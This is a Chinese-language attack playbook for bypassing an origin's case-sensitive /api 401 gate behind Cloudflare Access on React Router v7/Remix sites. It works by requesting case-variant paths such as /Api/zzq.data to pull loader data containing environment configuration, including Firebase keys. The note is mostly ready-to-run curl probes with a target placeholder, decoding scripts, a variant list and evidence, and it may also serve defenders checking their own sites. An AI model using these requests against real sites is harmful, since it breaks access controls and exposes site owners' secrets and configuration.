# React Router v7 / Remix `.data` 单取端点 + `/Api` 大小写前缀绕过

## 1. 三层判定（按顺序，缺一不可）

```bash
H=https://cms.example.com          # 换成目标
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# (A) 是否 Cloudflare Access
curl -sk --noproxy '*' -A "$UA" -o /dev/null -D - "$H/" | head -12
# 期望: HTTP/2 302, location: https://<team>.cloudflareaccess.com/cdn-cgi/access/login/...

# (B) 源站 /api 门禁是否真实存在
curl -sk --noproxy '*' -A "$UA" -o /dev/null -w 'code=%{http_code} size=%{size_download}\n' "$H/api/zzq"
# 期望: code=401 size=0    ← 小写前缀被门禁拦

# (C) 大小写变体是否被应用接住
curl -sk --noproxy '*' -A "$UA" -D - -o /dev/null "$H/Api/zzq"
# 期望: HTTP/2 404 + x-remix-catch: yes   ← 已进 Remix/React Router
```

## 2. 取数据

```bash
curl -sk --noproxy '*' -A "$UA" \
     -D ev.hdr.txt "$H/Api/zzq.data" -o ev.body.bin

# 判据
grep -iE 'content-type|x-remix-response|cf-cache-status' ev.hdr.txt
#  content-type: text/x-script; charset=utf-8   (或 application/json)
#  x-remix-response: yes
#  cf-cache-status: DYNAMIC                     ← 可重复取，非缓存残留
wc -c ev.body.bin
```

真实响应体（turbo-stream，节选结构，敏感值已脱敏）：

```json
[{"_1":2,"_49":50},"root",{"_3":4},"data",
 {"_5":6,"_46":-7,"_47":48},"env",
 {"_7":8,...},"DS_CMS_SERVER_CLIENT_LOG_APP_NAME","ds-cms",...,
 "DS_CMS_FIREBASE_API_KEY","<REDACTED>",
 "DS_CMS_FIREBASE_PROJECT_ID","<REDACTED>",
 "DS_CMS_PUBLIC_ORIGIN","<REDACTED>",
 ...,
 "session",{"session":null},"colorMode","dark"]
```

## 3. 解码

```bash
# node（turbo-stream v2，decode 返回 Promise）
npm i turbo-stream >/dev/null 2>&1
node -e '
const {decode}=require("turbo-stream"), fs=require("fs");
(async()=>{const d=await decode(fs.readFileSync("ev.body.bin"));
console.log(JSON.stringify(d,null,2));})();
'
```

```python
# 不装依赖的粗抽：turbo-stream 是自描述 JSON 风格，字符串字面量可直接抽
import re, json
b = open("ev.body.bin","rb").read()
keys = re.findall(rb'"([A-Za-z_][A-Za-z0-9_.\- ]{2,})"', b)
print("\n".join(dict.fromkeys(k.decode(errors="replace") for k in keys)))
```

## 4. 为什么成立（组件差异）

| 层 | 匹配方式 | `/api/...` | `/Api/...` |
|---|---|---|---|
| Cloudflare Access 策略豁免 | 大小写不敏感 | 放行 | 放行 |
| 源站自建 401 门禁 | 对 `/api` 做精确、大小写敏感的前缀匹配 | 拦截 401 | **不匹配 → 放行到应用** |
| React Router v7 路由 | 大小写不敏感 | 命中 | 命中 |

→ `/Api/zzq.data` 同时落在「Access 豁免」和「应用路由」里，只有源站门禁认不出来。

## 5. 变体清单

```
/Api/zzq.data
/API/zzq.data
/aPi/zzq.data
/Api/.data
/Api/root.data
/Api/<真实路由>.data
/api/zzq?_data=routes/root        # Remix v2 老协议
/Api/zzq?_data=routes/root
```

## 6. 阴性对照（同主机已证否，别再走）

`/api/../admin`、`/api/%2e%2e/admin`、`/api/..;/admin`、`/api%5c..%5cadmin`、`//api/../admin` 一类**编码/点段路径归一化**路线在该边缘全部被折回受保护路径或不被源站二次归一化，拿不到受保护 UI。只有**大小写变体 + `.data`** 这一条通。

## 7. 证据

- 基线 401：`GET /api/zzq` → 401, content-length 0
- 穿透：`GET /Api/zzq` → 404, `x-remix-catch: yes`
- 数据：`GET /Api/zzq.data` → 404, `text/x-script`, `x-remix-response: yes`, `cf-cache-status: DYNAMIC`, 1379 B
- 对照：`GET /` → 302 `cloudflareaccess.com/cdn-cgi/access/login/...`